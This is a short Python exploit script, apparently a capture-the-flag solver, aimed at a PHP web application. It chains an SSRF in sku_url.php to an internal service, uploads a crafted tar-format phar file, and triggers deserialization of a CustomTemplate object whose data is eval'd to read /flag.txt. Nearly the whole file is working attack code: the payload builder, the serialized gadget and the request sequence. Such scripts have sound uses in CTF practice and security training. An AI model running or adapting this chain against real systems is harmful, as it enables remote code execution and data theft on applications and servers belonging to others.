import sys, re, base64, tarfile, html, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# SSRF in sku_url.php (url must use port 4455) reaches the internal skumodel service.
# 1) sku_process stores a base64 "jpg" blob in /tmp (arbitrary file upload): we upload a tar-format phar.
# 2) sku_read opens phar://<file>/manifest and unserializes it: a CustomTemplate whose data is eval'd.
code = "echo 'PHX7'.file_get_contents('/flag.txt').'PHX7';"
ser = 'O:14:"CustomTemplate":2:{s:8:"template";s:1:"x";s:4:"data";s:%d:"%s";}' % (len(code), code)
ti = tarfile.TarInfo('manifest'); ti.size = len(ser)
# minimal tar (header, data block, end blocks) to keep the URL short
tar = ti.tobuf(format=tarfile.USTAR_FORMAT) + ser.encode().ljust(512, b'\0') + b'\0' * 1024
blob = base64.b64encode(tar).decode()
def ssrf(url):
    body = urllib.request.urlopen(base + '/sku_url.php', urllib.parse.urlencode({'url': url}).encode()).read().decode(errors='replace')
    return html.unescape(body)
r = ssrf('http://skumodel:4455/sku_process?' + urllib.parse.urlencode({'data': blob}))
path = re.search(r'"file_path":"([^"]+)"', r).group(1).replace('\\/', '/')
r = ssrf('http://skumodel:4455/sku_read?' + urllib.parse.urlencode({'file_path': path}))
m = re.search(r'FLAG\{[^}]+\}', r)
if m:
    print(m.group(0)); sys.exit(0)
print(r[-1500:], file=sys.stderr)
sys.exit(1)
